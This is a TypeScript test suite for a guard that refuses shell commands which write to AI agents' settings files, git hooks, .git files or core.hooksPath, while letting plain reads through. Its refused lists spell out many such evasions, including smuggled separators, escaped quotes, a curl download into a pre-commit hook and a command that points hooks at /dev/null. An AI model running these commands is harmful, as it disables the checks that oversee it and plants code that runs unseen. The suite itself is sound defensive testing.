    (f) => `(gci ${f} | Select-Object -ExpandProperty FullName).Replace('a','b')`, (f) => `((gi ${f}).Name).Replace('a','b')`, (f) => `((gi ${f}).Directory.FullName).Replace('a','b')`,
    (f) => `(gci ${f} | % { $_.Name }).Replace('a','b')`, (f) => `(gci ${f} | ForEach-Object -MemberName BaseName).Replace('a','b')`, (f) => `(gi ${f}).ToString().Replace('a','b')`,
    (f) => `$f = gi ${f}; $f.Extension.Replace('a','b')`, (f) => `(Get-Content ${f} -Raw).Replace('a','b'); (gi ${f}).Length`, (f) => `gi ${f}; "a b".Replace(' ','_'); ('x-y').Replace('-','_')`,
    // a double-quoted string and [string]'s own calls give a string too
    (f) => `gi ${f}; "$pwd".Replace('a','b')`, (f) => `gci ${f} | % { "$($_.Name)".Replace('a','b') }`, (f) => `gi ${f}; [string]::Join(',', $names).Replace('a','b')`,
    (f) => `cat ${f} && node -e "const s = 'a'; s.replace('a','b'); Object.create(null)"`,
    // read-only Open, and other languages' open
    (f) => `(gi ${f}).Open('Open','Read')`, (f) => `$f = gi ${f}; $f.Open('Open', 'Read')`, (f) => `$f = gi ${f}; $f.Open([IO.FileMode]::Open, [IO.FileAccess]::Read)`,
    (f) => `python3 -c "print(Path('${f}').open('r').read())"`,
    // ordinary commands that hold the words
    (f) => `pnpm test src/api.delete.test.ts && cat ${f}`, (f) => `cat ${f}; echo 'delete'`, (f) => `cat ${f}; echo "100% delete-safe"`, (f) => `git commit -m "remove the .Delete() call" && cat ${f}`,
    (f) => `jq '.permissions' ${f}`, (f) => `cat ${f}; cat docs/x.attributes`, (f) => `cat ${f} && node -e "const m = new Map(); m.delete('a'); db.open('x')"`,
    (f) => `cat ${f} > /dev/null; echo $name.delete $` + `{name}.encrypt`, (f) => `(gi ${f}).Directory.Name.Replace('a','b')`, (f) => `$x = cat ${f}; $y.Open('Open','Read')`, (f) => `cat ${f}; $s.Replace('a','b')`,
  ];
  for (const role of ['builder', 'lead']) assert.deepEqual(wrongRows(targets.flatMap((f) => forms.map((w) => w(f))), targets.flatMap((f) => reads.map((w) => w(f))))(role), [], role);
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(targets.flatMap((f) => forms.map((w) => w(f))), [])(role), [], role);
});

test('long runs of takers and member names are judged in time', () => {
  const n = 30000;
  for (const c of [`gi .codex ${'.delete'.repeat(n)}`, `gi .codex .${' '.repeat(n * 6)}delete`, `gi .codex ${'% '.repeat(n * 2)}`, `gi .codex %${' '.repeat(n * 6)}x`, `gi .codex foreach${' '.repeat(n * 6)}x`,
    `gi .codex ${'foreach('.repeat(n)}`, `gi .codex ${'methods['.repeat(n)}`, `gi .codex ${"'isreadonly'".repeat(n)}`, `gi .codex 'isreadonly'${' '.repeat(n * 6)}x`, `gi .codex ${".value ".repeat(n)}`,
    `gi .codex ${"'attributes' .value ".repeat(n / 2)}`, `gi .codex .(${' '.repeat(n * 6)}x`, `gi .codex ${'.name.'.repeat(n)}replace`, `gi .codex .name${' '.repeat(n * 6)}x`, `${'gi '.repeat(n * 2)}.codex`,
    `gi .codex ${'-membername '.repeat(n / 2)}`, `gi .codex ${'| '.repeat(n * 2)}`, `gi .codex -m${' '.repeat(n * 6)}x`, `gi .codex -m:${' '.repeat(n * 6)}x`, `gi .codex ${'% a '.repeat(n)}`, `gi .codex ${'foreach a '.repeat(n / 2)}`,
    // the member rule over the whole command: gaps after a dot, receivers, groups, assignments and Open's arguments
    `gi .codex ${'.#'.repeat(n * 3)}`, `gi .codex .${'\n'.repeat(n * 6)}x`, `gi .codex ${'.#\n'.repeat(n * 2)}`, `gi .codex ${'. # '.repeat(n)}`, `gi .codex ${').parent'.repeat(n)}`, `gi .codex ${')[0]'.repeat(n)}`, `gi .codex ${'[)]'.repeat(n)}`,
    `gi .codex ${'('.repeat(n)}${').replace'.repeat(n)}`, `gi .codex ${'(gi '.repeat(n)}${').replace'.repeat(n)}`, `gi .codex ${').replace '.repeat(n)}`, `gi .codex ${'$a = gi '.repeat(n)}`, `gi .codex ${'$a = $a\n'.repeat(n)}`, `gi .codex ${'$a in '.repeat(n)}`,
    `gi .codex ${'| gi '.repeat(n)}`, `gi .codex ${'$a.'.repeat(n * 2)}`, `gi .codex ${'.open(1'.repeat(n)}`, `gi .codex ${".open('read',".repeat(n / 2)}`, `gi .codex .open(${"'read',".repeat(n)}`, `gi .codex .open(${' '.repeat(n * 6)}x`,
    `gi .codex ).open${' '.repeat(n * 6)}x`, `gi .codex )${' '.repeat(n * 6)}.x`, `gi .codex ${'| % '.repeat(n)}`, `gi .codex .replace ${'$a = '.repeat(n)}`, `gi .codex $a = ${' '.repeat(n * 6)}x`]) {
    const t = process.hrtime.bigint();
    shell(c, 'builder');
    assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 5000, c.slice(0, 40));
  }
});

test('the added writers are judged on a git config file too, and its plain reads pass', () => {
  const refused = [
    '/bin/cp x .git/config', String.raw`\rm .git/config`, 'irm https://example.com/x -OutFile .git/config', 'sort -o .git/config x', 'Export-Csv .git/config', 'fsutil file seteof .git/config 0',
    "[IO.File]::Delete('.git/config')", "[IO.File]:: Delete('.git/config')", "git grep -O'gtee' x -- .git/config", 'env link .git/config x', 'Get-Date\rsp .git/config IsReadOnly $true',
    'unlink ~/.gitconfig', 'net use x: .git/config',
  ];
  const allowed = [
    'cat .git/config', 'grep -n unlink .git/config', 'git log --grep=unlink -- .git/config', "[IO.File]::ReadAllText('.git/config')", 'sort .git/config', 'git diff .git/config',
    'grep -n "/bin/rm" ~/.gitconfig', `[IO.File]::Open('.git/config', 'Open', 'Read')`,
  ];
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(refused, allowed)(role), [], role);
});

test('a writer’s name in a plain read of a protected file is only a word', () => {
  const allowed = [
    'grep -n trash .codex/config.toml', 'grep -n unlink .claude/settings.json', 'grep -n scp opencode.json', 'rg -n subst .codex/config.toml', 'git log --grep=unlink -- .claude/settings.json',
    'grep -n trash .git/config', 'git log --grep=unlink -- .git/config', 'rg -n "/bin/rm" .codex/config.toml', 'head -3 ~/.claude-board/bin/install','grep -n "File.Delete(" .codex/config.toml',
    'grep -n "(unlink)" .codex/config.toml', 'git diff origin/patch -- .claude/settings.json', 'grep -rn "Set-Item" .codex/config.toml', 'Select-String -Pattern unlink .codex/config.toml',
    'diff ~/.claude-board/x/move /tmp/a', 'grep -n "sort -o" .codex/config.toml', 'grep -n link .codex/config.toml', 'cd .codex && grep -n unlink config.toml',
    `[IO.File]::Open(".codex/config.toml","Open","Read")`, `$s = [System.IO.File]::Open('.codex/config.toml', 'Open', 'Read', 'ReadWrite')`,
    'cat $' + '{HOME}/.claude-board/bin/rm', 'if grep -q split .codex/config.toml; then echo y; fi', 'grep -n "# unlink" .codex/config.toml',
    'grep -E "trash|unlink|scp" .codex/config.toml', 'rg -n "Tee-Object;subst" .codex/hooks.json', 'cat .codex/config.toml | grep -c split',
  ];
  const refused = ['unlink .git/config', 'echo x | Tee-Object .git/config', 'cat (unlink .git/config)', 'echo "x; cat " (unlink .git/config) "', 'trash ".codex/config.toml"'];
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(refused, allowed)(role), [], role);
});

// #5111: inside a quoted command line the quote after a file's name is escaped
test('a fenced file in escaped quotes inside a command line is still that file', () => {
  const files = ['.claude/settings.json', '.codex/hooks.json', '.codex/config.toml', 'opencode.json', '.git/config', '.gitconfig', '.git/hooks/pre-commit'];
  const refused = files.flatMap((f) => [
    `bash -c "echo x | tee -a \\"${f}\\""`, `bash -c "cp x \\"${f}\\""`, `bash -c "sed -i s/a/b/ \\"${f}\\""`, `sh -c "rm \\"${f}\\""`,
    `bash -c "bash -c \\"cp x \\\\\\"${f}\\\\\\"\\""`,
    // the PR 308 review's shapes: a move, and a redirect
    `bash -c "mv x \\"${f}\\""`, `bash -c "echo x > \\"${f}\\""`, `bash -c "echo x >> \\"${f}\\""`, `sh -c "cat x >\\"${f}\\""`, `bash -c "bash -c \\"echo x > \\\\\\"${f}\\\\\\"\\""`,
  ]);
  const allowed = files.flatMap((f) => [`bash -c "cat \\"${f}\\""`, `bash -c "grep -n x \\"${f}\\""`, `bash -c "cp a b; cat \\"${f}\\""`]);
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(refused, allowed)(role), [], role);
});

// #5111: a separator inside a quoted target ends no command, so the writer and the name belong together
test('a writer is judged with a quoted target that holds a separator', () => {
  const files = ['.claude/settings.json', '.codex/hooks.json', 'opencode.json', '.git/config', '.git/hooks/pre-commit'];
  const refused = files.flatMap((f) => [
    `cp x "a;b/../${f}"`, `tee "a;b/../${f}"`, `cp x 'a|b/../${f}'`, `sed -i s/a/b/ "a|b/../${f}"`, `echo x | tee -a "a&b/../${f}"`, `cp x "a;b/${f}"`,
    `cp x "a b;c/../${f}"`, `Copy-Item x "a b&c/../${f}"`, `bash -c "cp x \\"a;b/../${f}\\""`, `bash -c 'cp x "a|b/../${f}"'`,
  ]);
  const allowed = [
    ...files.flatMap((f) => [`grep -n x "a;b/../${f}"`, `cat 'a|b/../${f}'`, `bash -c "cat \\"a;b/../${f}\\""`, `grep -E "a|b" ${f}`, `echo "a;b" && cat ${f}`]),
    'bash -c "rm -rf /tmp/x; cat .claude/settings.json"', 'bash -c "cd /repo; cat docs/../.claude/settings.json"', 'sed -i "s|x|y|" notes.md; cat .git/config',
    'cp "a;b" /tmp/x && cat .codex/config.toml', `cb log 1 "tee 'a|b/../.claude/settings.json' is refused"`,
  ];
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(refused, allowed)(role), [], role);
  for (const role of ['builder', 'lead']) assert.deepEqual(wrongRows([], [`git commit -m 'cp x "a;b/../.git/config" is refused'`])(role), [], role);
});

// #5111: hooks run code, a .git file points git at another folder, and GIT_DIR names the folder with both
test('no seat writes a git hooks folder, a .git file or the config GIT_DIR names', () => {
  const refused = [
    'echo x > .git/hooks/pre-commit', 'cp x .git/hooks/pre-commit', 'chmod +x .git/hooks/pre-commit', 'tee .git/hooks/pre-push < x', 'rm .git/hooks/pre-commit', 'mv x .git/hooks',
    'sed -i s/a/b/ .git/hooks/pre-commit', 'cp x ../wt/.git/hooks/post-checkout', 'cp x .git/modules/m/hooks/pre-commit', 'cp x .git/worktrees/w/hooks/pre-commit',
    String.raw`Set-Content -Path .git\hooks\pre-commit -Value x`, 'cp x ".git/ho""oks/pre-commit"', 'echo x > ".git/hooks/pre-commit"', 'echo x > "a b/../.git/hooks/pre-commit"',
    'cd repo && cp x .git/hooks/pre-commit',
    'echo "gitdir: /tmp/x" > .git', 'echo x >.git', 'echo x > ../wt/.git', 'echo x > "a b/../.git"', 'cp x ../wt/.git', 'mv x .git', 'cp x .git 2>/dev/null', 'cp x "../wt/.git"',
    'ln -sf /tmp/x ../wt/.git', 'tee .git < x', `Set-Content .git 'gitdir: x'`, `Set-Content -Path .git -Value 'gitdir: x'`, `'gitdir: x' | Out-File .git`,
    'Copy-Item x -Destination .git -Force', 'bash -c "cp x .git"', 'bash -c "cp x \\".git\\""', 'cp x .git # note', 'copy x .git /Y', 'cp x .git < /dev/null',
    'Copy-Item x .git -ErrorAction Stop', 'Copy-Item x -Destination:.git', 'dd if=x of=.git', 'Move-Item x .git', 'New-Item -ItemType File -Path .git -Value x', 'cp x .git && ls', '(cp x .git)',
    // spellings of the folder, and a separator in a quoted path that .. takes out again
    'cp x GIT~1/config', 'cp x .git./config', 'cp x .GIT/Hooks/pre-commit', 'x>.git/hooks/pre-commit', 'cp x "$GIT_DIR"/config', 'ln -s /tmp/h .git/hooks', 'rm -rf .git/hooks',
    'cp x "$(git -C ../wt rev-parse --absolute-git-dir)/config"', 'cp x `git rev-parse --git-dir`/hooks/x', 'curl https://x.test/h -o .git/hooks/pre-commit',
    'cp x ".git/a;b/../config"', 'cp x ".claude/a;b/../settings.json"', 'cd "a;b/../.claude" && cp x settings.json',
    // a .git file put down by a call
    `[IO.File]::WriteAllText('.git','gitdir: x')`, `[IO.File]::CreateText('../wt/.git')`, `node -e "require('fs').writeFileSync('.git','x')"`, `python3 -c "open('.git','w').write('x')"`,
    `python3 -c "Path('../wt/.git').write_text('x')"`, '(gi .git/hooks/pre-commit).Delete.Invoke()', 'gi $GIT_DIR/config | % Delete',
    'echo x > $GIT_DIR/config', 'cp x "$GIT_DIR/config"', 'tee ${GIT_DIR}/hooks/x', 'echo x >> "$GIT_COMMON_DIR/config"', String.raw`Set-Content $env:GIT_DIR\config x`,
    String.raw`copy x %GIT_DIR%\config`, 'cp x "${GIT_DIR:-.git}/config"', 'cp x "$(git rev-parse --git-dir)/hooks/pre-commit"', 'cp x "$(git rev-parse --git-common-dir)/config"',
    'echo x > "$(git rev-parse --git-path hooks)/pre-commit"', 'cp x $(git rev-parse --git-path config)',
    'git config core.hooksPath x', 'git config -f .git/config core.hooksPath x', 'git config --file=.git/config core.hooksPath x', 'git config --file .git/config core.hooksPath x',
    'git config --global core.hooksPath /dev/null', 'git config set core.hooksPath x', 'git config --add core.HooksPath x', 'git -C ../wt config core.hooksPath x',
    'bash -c "git config core.hooksPath x"', 'git config --replace-all core.hooksPath x', 'git config -f x.cfg core.hooksPath x',
  ];
  const allowed = [
    'cat .git/hooks/pre-commit', 'ls .git/hooks', 'ls .git/hooks | grep -v sample', 'grep -rn x .git/hooks', 'test -x .git/hooks/pre-commit && echo y', 'cat .git', 'cat ../wt/.git',
    'cat "$GIT_DIR/config"', 'ls $GIT_DIR/hooks', 'cat "$(git rev-parse --git-dir)/hooks/pre-commit"', 'git status', 'echo x > .gitignore', 'cp x .gitattributes', 'cp x repo.git',
    'cp x .github/workflows/a.yml', 'echo x > "a b/../.git/info/exclude"', 'cp x src/hooks/a.ts', 'cp x kit/hooks.md', 'tar --exclude=.git -czf /tmp/a.tgz .',
    'tar --exclude .git -czf /tmp/a.tgz .', 'rsync -a --exclude .git ./ /tmp/c/', 'rsync -a ./ /tmp/c/ --exclude .git', 'rsync -a ./ /tmp/c/ --exclude=.git',
    String.raw`Copy-Item . C:\tmp\x -Recurse -Exclude .git`, 'rm -rf /tmp/clone/.git', 'cp -r .git /tmp/backup', 'cp -r /tmp/a/.git/info /tmp/b', 'find . -name .git', 'du -sh .git',
    'cp x y; ls .git', 'git config core.hooksPath', 'git config --get core.hooksPath', 'git config --get core.hooksPath 2>/dev/null', 'git config get core.hooksPath',
    'git config --unset core.hooksPath', 'git config --list', 'git config -f .git/config user.name x', 'grep -rn "core.hooksPath" cli/',
    'git config --show-origin core.hooksPath', 'git config core.hooksPath || echo none', 'git config --default .husky core.hooksPath', 'git config --type=path core.hooksPath',
    'mv .git .git.bak', 'docker cp x:/app/.git /tmp/x', 'cp -r repo/.git/ /tmp/x', String.raw`robocopy src dst /E /XD .git`, String.raw`Copy-Item -Recurse -Exclude .git,node_modules . C:\tmp\x`,
    'zip -r out.zip . -x .git', 'echo "see .git/hooks for details" | tee notes.txt', 'rm -rf .git', 'mkdir -p /tmp/x/.git', 'cat .git | tee /tmp/out', 'ls .git > /tmp/list.txt',
    'GIT_DIR=.git git log > out.txt', 'cp x $GITHUB_DIR/config', 'cp x .git-blame-ignore-revs', 'tee -a .git/info/exclude < x', 'cp -r hooks docs/', 'cp hooks/session-start.mjs /tmp/',
    `node -e "require('fs').readFileSync('.git','utf8')"`, `python3 -c "print(open('.git').read())"`, `[IO.File]::ReadAllText('.git')`, '(gi .git/hooks/pre-commit).Length',
    'cb log 1 "cp x $GIT_DIR/config is refused; git config core.hooksPath x too"',
  ];
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(refused, allowed)(role), [], role);
  const messages = ['git commit -m "docs: cp x .git/hooks/pre-commit and echo x > .git are refused"', 'git commit -m "fix: git config core.hooksPath x is refused"'];
  for (const role of ['builder', 'lead']) assert.deepEqual(wrongRows([], messages)(role), [], role);
});

test('long runs of dots, git words, quotes and separators are judged in time', () => {
  const n = 40000;
  for (const c of [`x ${'.'.repeat(n * 8)} .git`, `x ${'.g'.repeat(n * 3)}`, `x ${'. '.repeat(n * 3)}.git`, `cp ${'.git '.repeat(n)}`, `cp x ${'.git/'.repeat(n)}`, `${'cp '.repeat(n)}.git`,
    `cp x ${'--exclude '.repeat(n)}.git`, `cp x .git${' '.repeat(n * 5)}y`, `cp x .git ${'>a '.repeat(n)}`, `cp x ${'"a;'.repeat(n)} .git`, `cp x "${';'.repeat(n * 5)} .git`,
    `cp x "${'a;/../'.repeat(n)}" .git`, `cp x "${'..'.repeat(n * 3)} .codex`, `cp x ${'"'.repeat(n * 5)}.. .codex`, `cp x "${'/'.repeat(n * 5)}.. .codex`,
    // (tee here: a long backslash run beside a search or copy word is slow in another rule, #5115)
    `tee x ${'\\'.repeat(n * 5)}" .git/config`, `tee x .git/config${'\\'.repeat(n * 5)}`, `tee x .claude${'\\'.repeat(n * 5)}x`, `tee x "$GIT_DIR${'\\'.repeat(n * 5)}`, `cp x ${'$GIT_DIR'.repeat(n)}`, `cp x ${'git rev-parse '.repeat(n / 2)}config`,
    `cp x ${'$GIT_DIR:'.repeat(n)} config`, `cp x ${'rev-parse --a '.repeat(n / 2)}config`, `cp x .git${'.'.repeat(n * 5)}x`, `cp x "${' -dest:'.repeat(n)}.git`, `cp x .git ${'-exclude '.repeat(n)}`, `cp x .git ${'/xd '.repeat(n)}`,
    `cp .git -dest${':'.repeat(n * 5)}x`, `cp .git -dest${' '.repeat(n * 5)}x`, `cp .git ${'of='.repeat(n * 2)}x`, `cp .git ${'"of='.repeat(n)}x`, `cp .git -exclude${'='.repeat(n * 5)}`, `cp .git ${'-ea:'.repeat(n * 2)}`,
    `cp .git ${'<'.repeat(n * 5)}`, `cp .git ${'#'.repeat(n * 5)}`,
    `cp x git${' '.repeat(n * 5)}rev-parse config`, `${'git config core.hooksPath '.repeat(n / 4)}`]) {
    const t = process.hrtime.bigint();
    shell(c, 'builder');
    assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 5000, c.slice(0, 40));
  }
});

test('a long run of linker words, paths and redirects into substitutions is judged in time', () => {
  for (const c of [`x .codex ${'/bin/'.repeat(30000)}`, `x .codex ${'bin/r'.repeat(30000)}`, `x .codex ${'\\'.repeat(100000)}rm`, `fsutil ${'a '.repeat(60000)}.codex`, `${'fsutil '.repeat(20000)}.codex`,
    `.codex ${'File.'.repeat(30000)}`, `.codex ${'>$('.repeat(30000)}`, `.codex >$(${'(a)'.repeat(40000)}`, `.codex ${'>"'.repeat(40000)}`, `.codex >"${'a'.repeat(200000)}`, `.codex ${'>`'.repeat(40000)}`, `.codex >${'$(a)'.repeat(30000)}`,
    `python3 .codex ${'link '.repeat(30000)}`, `.codex ${'net '.repeat(30000)}`, `cat .codex ${'/rm '.repeat(30000)}`, `cat .codex ${'$ '.repeat(60000)}`, `${'('.repeat(100000)}cat .codex /rm`,
    `sort .codex ${'-a '.repeat(30000)}`, `${'sort '.repeat(30000)}.codex`, `.codex ${'-out'.repeat(30000)}`, `.codex ${'export-'.repeat(30000)}`, `.codex ${'gio '.repeat(30000)}`, `.codex ${'\\rm'.repeat(30000)}`,
    // a formatter's name over and over made each one read the rest of the segment for its write flag
    `${'prettier '.repeat(45000)}.codex`, `.codex ${'/bin/eslint '.repeat(34000)}`,
    // PR 300 review: wrappers, reads, quotes and .NET names
    `${'env '.repeat(60000)}.codex`, `${'X=1 '.repeat(60000)}.codex`, `${'(env) '.repeat(40000)}.codex`, `cat ${'"x" '.repeat(50000)}.codex /rm`, `${'cat .codex /rm;'.repeat(15000)}`,
    `cat .codex /rm ${'"'.repeat(150001)}`, `cat .codex /rm${' '.repeat(200000)}x`, `cat .codex /rm ${')'.repeat(200000)}x`, `less .codex /rm${' '.repeat(200000)}`, `.codex ${']::'.repeat(60000)}`,
    `.codex ${'$a::'.repeat(40000)}`, `.codex ]${' '.repeat(200000)}`, `.codex $${'a:'.repeat(100000)}`, `.codex ${'). '.repeat(50000)}`, `[IO.File]::Open(${' '.repeat(200000)}.codex`,
    `sort .codex ${'--o'.repeat(40000)}`, `.codex ${'find -exec '.repeat(20000)}`,
    // PR 300 re-review: member gaps, block comments, type names, reflection and git grep's options
    `.codex ${'::#'.repeat(60000)}`, `.codex ${'].#'.repeat(60000)}`, `.codex ${'] .#'.repeat(50000)}\nx`, `.codex ::${'\n'.repeat(200000)}x`, `.codex ::#${'a'.repeat(200000)}`, `.codex ${'::\n'.repeat(60000)}`, `.codex ${'::#\n'.repeat(50000)}`,
    `.codex ]${' '.repeat(200000)}.#x\n`, `.codex ${'<#'.repeat(100000)}`, `.codex ${'<##>'.repeat(50000)}`, `.codex ${'\r'.repeat(200000)}x`, `.codex ${'file,'.repeat(40000)}`, `.codex file${' '.repeat(200000)}x`, `.codex file,${' '.repeat(200000)}x`,
    `.codex ${'.getmethod'.repeat(20000)}`, `.codex .${' '.repeat(200000)}x`, `git grep ${'-a'.repeat(100000)} .codex /rm`, `git grep ${'-'.repeat(200000)} .codex /rm`, `git grep .codex ${'$a'.repeat(100000)} /rm`,
    `.codex ${'.open('.repeat(30000)}`, `.codex .open(${' '.repeat(200000)}x`, `.codex ${'.create('.repeat(25000)}`, `.codex .${' '.repeat(200000)}isreadonly${' '.repeat(100000)}x`, `.codex ).${' '.repeat(200000)}x`,
    // a run of line ends made the definition pattern read it from every one (115 s on 400 KB, past the hook's timeout)
    `.codex ${'\n'.repeat(200000)}x`, `.codex ${'\n '.repeat(100000)}x`, `.codex ${'\r\n'.repeat(100000)}x`]) {
    const t = process.hrtime.bigint();
    evaluate({ tool: 'shell', command: c, role: 'builder' });
    assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 5000, c.slice(0, 60));
  }
});

test('a long run of delete words and switches is judged in time', () => {
  for (const c of [`rd${'/s'.repeat(100000)}x .codex`, `del/a:${'x'.repeat(100000)} .codex`, `${'rd/s'.repeat(30000)} .codex`, `find .codex ${'-delet '.repeat(20000)}`, `${'find '.repeat(30000)}.codex`, `find .codex ${'-exec x \\; '.repeat(20000)}`, `find .codex ${'-fprin '.repeat(20000)}`,
    // PR 294 re-review: a run of switches whose values hold the next command word
    `${'del/a:'.repeat(60000)}. .codex`, `${'rd/a:'.repeat(60000)}. .codex`, `${'$'.repeat(200000)} .codex`, `"${' '.repeat(100000)}${'"rd '.repeat(30000)} .codex`, `${'rd - '.repeat(40000)}.codex`, `${'$x = '.repeat(40000)}.codex`,
    `${'"'.repeat(200000)} .codex`, `${'" . '.repeat(50000)}.codex`, `${'= . '.repeat(50000)}.codex`, `(${' '.repeat(200000)}. .codex`, `"rd"${' '.repeat(200000)}" .codex`]) {
    const t = process.hrtime.bigint();
    shell(c, 'builder');
    assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 5000, c.slice(0, 40));
  }
});

// #5106: a copier or linker named by its full path, with no destination, writes to the folder the shell stands in
test('#5106: a full-path copier with no destination in ProgramData is refused, and ordinary ones pass', () => {
  const refused: [string, string?][] = [
    ['cd C:/ProgramData && /bin/ln x'], ['cd C:/ProgramData && /usr/bin/cp x'], ['/bin/ln x', 'C:/ProgramData'], ['/usr/bin/cp x', 'C:/ProgramData'],
    ['C:/Windows/System32/xcopy.exe x', 'C:/ProgramData'], ['/bin/mv x', 'C:/ProgramData'], ['cd C:/ProgramData; C:/Windows/System32/xcopy.exe x'],
  ];
  const allowed: [string, string?][] = [
    ['/usr/bin/cp x', '/tmp'], ['/usr/bin/cp x'], ['C:/Windows/System32/xcopy.exe x', 'C:/tmp'], ['cd /tmp && /bin/cp x'], ['/usr/bin/cp x y', 'C:/tmp'],
  ];
  const run = ([command, cwd]: [string, string?]) => evaluate({ tool: 'shell', command, role: 'builder', cwd });
  assert.deepEqual(refused.filter((r) => run(r).allow).map((r) => `must refuse: ${r}`), []);
  assert.deepEqual(allowed.filter((r) => !run(r).allow).map((r) => `must allow: ${r}`), []);
});

// #5106 review: a second cd from the home folder, a cd - that is no cd home, and a parent of the machine-wide folder as the cwd
test('#5106: cd into a relative agent folder from home, cd -, and a parent folder as the cwd', () => {
  const run = (command: string, cwd?: string) => evaluate({ tool: 'shell', command, role: 'builder', cwd });
  const refused: [string, string?][] = [
    ['cd ~ && cd .gemini && echo x > settings.json'], ['cd .gemini && echo x > settings.json', '/home/u'], ['Set-Location .gemini; Set-Content settings.json x', 'C:/Users/u'],
    ['cd ~ && cd .agents && echo x > hooks.json'], ['cp -r x/opencode .', '/etc'], ['mv x/opencode .', '/etc'], ['cp -r x/opencode .', '/Library/Application Support'],
  ];
  const allowed: [string, string?][] = [['cd /tmp && cd - && echo x > .gemini/styleguide.md'], ['cd ~ && cd docs && echo x > a.md'], ['cp -r x/y .', '/etc']];
  assert.deepEqual(refused.filter((r) => run(...r).allow).map((r) => `must refuse: ${r}`), []);
  assert.deepEqual(allowed.filter((r) => !run(...r).allow).map((r) => `must allow: ${r}`), []);
});

// #5106 third review: cd - goes back to the previous folder, pushd and popd keep a stack of them
test('#5106: cd - and popd return to the previous folder, home or not', () => {
  const run = (command: string, cwd?: string) => evaluate({ tool: 'shell', command, role: 'builder', cwd });
  const refused: [string, string?][] = [
    ['cd ~ && cd /tmp && cd - && echo x > .gemini/settings.json'], ['cd /tmp && cd - && echo x > .gemini/settings.json', '/home/u'],
    ['cd C:/tmp; cd -; Set-Content .gemini/settings.json x', 'C:/Users/u'], ['pushd ~ && pushd /tmp && popd && echo x > .agents/hooks.json'],
    ['cd ~ && pushd /tmp && popd && echo x > .gemini/settings.json'],
    // a subshell and a pipe stage move a shell of their own; cd -P - is cd -; what the reading cannot follow counts as home
    ['cd ~; (cd /tmp); echo x > .gemini/settings.json'], ['cd ~; (cd /tmp && cd -); cd /tmp; cd -; echo x > .gemini/settings.json'], ['cd ~; cd /tmp | cat; echo x > .gemini/settings.json'],
    ['cd ~; cd /tmp; cd -P -; echo x > .gemini/settings.json'], ['cd ~; cd /tmp; cd -L - && echo x > .gemini/settings.json'],
    ['cd ~; popd; echo x > .gemini/settings.json'], ['cd ~; dirs -c; popd; echo x > .gemini/settings.json'], ['cd ~; pushd; echo x > .gemini/settings.json'],
    ['cd ~; pushd /tmp; pushd +1; echo x > .gemini/settings.json'], ['cd ~; export OLDPWD=~; cd /tmp; cd -; echo x > .gemini/settings.json'],
    ['cd /tmp; (cd ~; cd -); echo x > .gemini/settings.json', '/home/u'],
    // a background job and |& are a subshell; the end of ( ) is found as the shell reads it (an escaped ), a comment); ~- and ~+ and $PWD are not a place
    ['cd /tmp & echo x > .gemini/settings.json', '/home/u'], ['echo |& cd /tmp; echo x > .gemini/settings.json', '/home/u'], ['(echo \\); cd /tmp); echo x > .gemini/settings.json', '/home/u'],
    ['(true # )\ncd /tmp); echo x > .gemini/settings.json', '/home/u'], ['cd ~; cd ~-; echo x > .gemini/settings.json'], ['cd ~; cd ~+; echo x > .gemini/settings.json'],
    ['cd ~; cd $PWD; echo x > .gemini/settings.json'], ['cd ~; cd .; echo x > .gemini/settings.json'], ['cd ~; case x in x) cd /tmp;; esac; echo x > .gemini/settings.json'], ['Push-Location C:/tmp; Pop-Location; Set-Content .gemini/settings.json x', 'C:/Users/u'],
  ];
  const allowed: [string, string?][] = [
    ['cd /tmp && cd - && echo x > .gemini/styleguide.md'],
    ['cd /tmp; ls | wc -l; echo x > .gemini/styleguide.md'],
  ];
  assert.deepEqual(refused.filter((r) => run(...r).allow).map((r) => `must refuse: ${r}`), []);
  assert.deepEqual(allowed.filter((r) => !run(...r).allow).map((r) => `must allow: ${r}`), []);
});

// #5106 round four: once at home, the folder leaves it only through cd X && ..., and only for that chain; any other cd away
// (a pipe or job the old lookback could not see, a body, a guard, a failing cd) leaves it unknown, and unknown is home
test('#5106: the folder leaves home only through cd X && ..., any other cd away is unknown (judged as home)', () => {
  const W = 'echo x > .gemini/settings.json';
  const run = (command: string, shell?: string) => evaluate({ tool: 'shell', command, role: 'builder', shell, cwd: '/home/u' });
  const refused = [
    `echo x |${'\n'.repeat(9)}cd /tmp\n${W}`, `echo x | # c\ncd /tmp\n${W}`, `echo x | \\\ncd /tmp\n${W}`, `{\ncd /tmp\n} | cat\n${W}`, `{\ncd /tmp\n} &\nwait\n${W}`,
    `if true; then\ncd /tmp\nfi | cat\n${W}`, `while true; do\ncd /tmp\nbreak\ndone | cat\n${W}`,
    `cd ~; cd /nonexistent; ${W}`, `cd ~; false && cd /tmp; ${W}`, `cd ~; true || cd /tmp; ${W}`, `cd ~; CD /tmp; ${W}`, `cd ~; cd /x; ${W}`, `cd ~\ncd /x\n${W}`,
    `cd ~ && cd /x && echo y; ${W}`, `cd ~ && { cd /x; }; ${W}`, `cd ~; cd /x && true; ${W}`, `Set-Location ~; Set-Location /x; Set-Content .gemini/settings.json x`,
  ];
  for (const command of refused) for (const shell of [undefined, 'bash', 'powershell']) {
    assert.equal(run(command, shell).allow, false, `must refuse: ${JSON.stringify(command)} (${shell})`);
  }
  const allowed = [`cd /tmp && ${W}`, `cd /tmp; ${W.replace('.gemini', 'docs')}`, `cd ~ && cd /x && echo y; echo z`, `cd /x && cd ~ && echo ok`];
  for (const command of allowed) assert.equal(run(command).allow, true, `must allow: ${JSON.stringify(command)}`);
});
